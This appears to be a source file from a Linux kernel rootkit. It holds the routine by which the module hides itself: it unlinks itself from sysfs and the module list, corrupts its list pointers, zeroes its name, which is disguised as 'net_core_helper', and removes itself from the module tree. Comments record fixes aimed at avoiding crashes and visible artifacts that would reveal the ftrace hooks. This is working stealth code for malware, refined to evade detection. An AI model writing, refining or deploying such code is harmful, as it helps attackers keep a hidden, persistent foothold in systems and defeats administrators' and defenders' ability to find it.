#include "../include/hide_module.h"
#include "../ftrace/ftrace_helper.h"
#include <linux/uaccess.h>

notrace void module_hide_mod_tree(void);
#define MODULE_HIDE_DELAY_MS 200

static struct module_hider_state hider_state = {0};
static void module_hide_deferred_work(struct work_struct *work);
static DECLARE_DELAYED_WORK(hide_work, module_hide_deferred_work);

static void module_hide_deferred_work(struct work_struct *work)
{
    module_hide_current();
}

static void __remove_from_sysfs(struct module *mod)
{
    struct kobject *kobj = &mod->mkobj.kobj;

    if (kobj && kobj->parent) {
        kobject_del(kobj);
        kobj->parent = NULL;
        kobj->kset = NULL;

        /* v7 audit fix: do NOT kobject_put(holders_dir) here. The module
         * owns that reference and mod_sysfs_rm() puts it again during
         * free_module — putting twice freed the kobject early and the
         * unload path then BUGged in kmem_cache_free (double free).
         * kobject_del alone unhides us from /sys/module. */
        mod->holders_dir = NULL;
    }
}

static void __remove_from_module_list(struct module *mod)
{
    if (!list_empty(&mod->list)) {
        list_del_init(&mod->list);

        mod->list.prev = (struct list_head *)0x37373731;
        mod->list.next = (struct list_head *)0x22373717;
    }
}

static void __sanitize_module_info(struct module *mod)
{
    mod->sect_attrs = NULL;
    memset(mod->name, 0, sizeof(mod->name));
}

static void __remove_symbols_from_kallsyms(struct module *mod)
{
    if (!mod->kallsyms)
        return;
    /* Keep symtab/strtab INTACT (v6.11 fix): ftrace's t_show() ->
     * print_rec() -> kallsyms_lookup() resolves our hooked functions.
     * Nulling them made every lookup for our IPs fail → print_rec()
     * returned -1 → WARN_ON_ONCE in t_show and an empty
     * enabled_functions (a trivially observable artifact).
     * Only the symbol COUNT and the module name are hidden; individual
     * symbols still resolve, but no "net_core_helper" tag shows up
     * because mod->name is zeroed (modname stays NULL → no "[name]"). */
    (void)mod; /* everything intact: symbols still resolve, and mod->name
                * is already zeroed by __sanitize_module_info() so no
                * "[net_core_helper]" tag appears anywhere. */
}


notrace void module_hide_current(void)
{
    struct module *mod = THIS_MODULE;

    if (hider_state.hidden)
        return;

    hider_state.saved_list_pos = mod->list.prev;
    hider_state.saved_parent = mod->mkobj.kobj.parent;

    __remove_from_sysfs(mod);
    __remove_from_module_list(mod);
    __sanitize_module_info(mod);
    __remove_symbols_from_kallsyms(mod);
    /* v6.4x: mod_tree removal ON (nch_self replaced all within_module).
     * MTREE_OFF build disables it for isolation. */
#ifndef MTREE_OFF
    module_hide_mod_tree();
#endif

    hider_state.hidden = true;
}

notrace void module_hide_current_deferred(void)
{
    if (!hider_state.hidden)
        schedule_delayed_work(&hide_work, msecs_to_jiffies(MODULE_HIDE_DELAY_MS));
}

notrace void module_hide_cancel_deferred(void)
{
    cancel_delayed_work_sync(&hide_work);
}

notrace bool module_is_hidden(void)
{
    return hider_state.hidden;
}

